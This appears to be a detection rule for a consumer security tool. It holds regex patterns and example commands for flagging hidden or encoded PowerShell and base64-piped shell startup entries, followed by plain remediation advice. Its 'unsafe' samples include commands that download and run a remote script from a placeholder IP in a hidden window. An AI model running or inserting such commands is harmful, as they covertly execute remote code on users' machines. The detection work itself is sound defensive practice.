---
title: It starts a hidden command
match:
  - 'powershell(\.exe)?["'']?\s.*-e(nc|ncodedcommand|c)?\s+["'']?[a-z0-9+/=]{40,}'
  - 'powershell(\.exe)?["'']?\s.*-w(in|indowstyle)?\s+(hidden|1)\b.*(http|iex|invoke-expression|appdata|\\temp\\)'
  - 'base64\s+(-d|--decode)\b.*\|\s*(ba|z|da)?sh\b'
unsafe:
  - 'powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA='
  - 'powershell -WindowStyle Hidden -Command "iex (iwr http://203.0.113.24/a.ps1)"'
  - 'sh -c "echo Y3VybCBodHRwOi8vMjAzLjAuMTEzLjI0 | base64 -d | sh"'
safe:
  - 'powershell.exe -ExecutionPolicy Bypass -File "C:\Program Files\Backup\backup.ps1"'
  - 'powershell -WindowStyle Hidden -File C:\Tools\wallpaper.ps1'
links:
  - https://attack.mitre.org/techniques/T1027/010/
---

## Why it is suspicious
The command is written so that nobody can read it, or it runs in a window that nobody sees and loads
more from somewhere. A good program has no reason to hide what it starts.

## What to do
1. Don't delete anything yet, and don't type a password on this computer.
2. Scan the whole computer with your antivirus program, like Microsoft Defender on Windows.
3. If it finds something, change your passwords from another device. In each account, also choose to
   sign out on all devices.
4. If it finds nothing, or you have no antivirus program, it can still be malware. Turn this entry
   off in the list of programs that start by themselves. On Windows, that is in the Task Manager,
   under `Startup apps`. On a Mac, it is in the settings, under `Login Items`. Let somebody look at
   it who knows computers well, before you start the computer again.
